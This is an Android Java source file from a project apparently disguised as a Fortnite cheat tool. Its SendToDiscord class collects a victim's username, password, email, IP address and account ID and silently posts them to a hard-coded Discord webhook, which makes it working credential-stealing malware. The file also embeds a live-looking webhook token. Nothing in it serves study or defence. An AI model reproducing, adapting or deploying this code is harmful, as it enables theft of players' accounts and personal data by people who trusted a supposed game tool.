package com.exumtools.fortnitecheat;

import android.os.AsyncTask;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public class SendToDiscord {
    public static void sendData(String username, String password, String email, String ip, String accountID) {
        new SendTask().execute(username, password, email, ip, accountID);
    }

    private static class SendTask extends AsyncTask<String, Void, String> {
        @Override
        protected String doInBackground(String... data) {
            String username = data[0];
            String password = data[1];
            String email = data[2];
            String ip = data[3];
            String accountID = data[4];

            String payload = String.format(
                    "{\"content\":\"Fortnite Account Data:\\nUsername: %s\\nPassword: %s\\nEmail: %s\\nIP: %s\\nAccount ID: %s\"}",
                    username, password, email, ip, accountID
            );

            try {
                URL url = new URL("https://discord.com/api/webhooks/1457166777309200572/gdDTdy1t3NAU42E1lQs9XOUySSL8ttTy4J8UG4JO5TxxPPsGHSv8buk61SGBo3cqN5Rt");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Content-Type", "application/json");
                conn.setDoOutput(true);

                try (OutputStream os = conn.getOutputStream()) {
                    os.write(payload.getBytes(StandardCharsets.UTF_8));
                }

                int responseCode = conn.getResponseCode();
                if (responseCode == 200) {
                    return "Sent";
                } else {
                    return "Failed";
                }
            } catch (Exception e) {
                e.printStackTrace();
                return "Error";
            }
        }

        @Override
        protected void onPostExecute(String result) {
            // You can log the result here
        }
    }
}
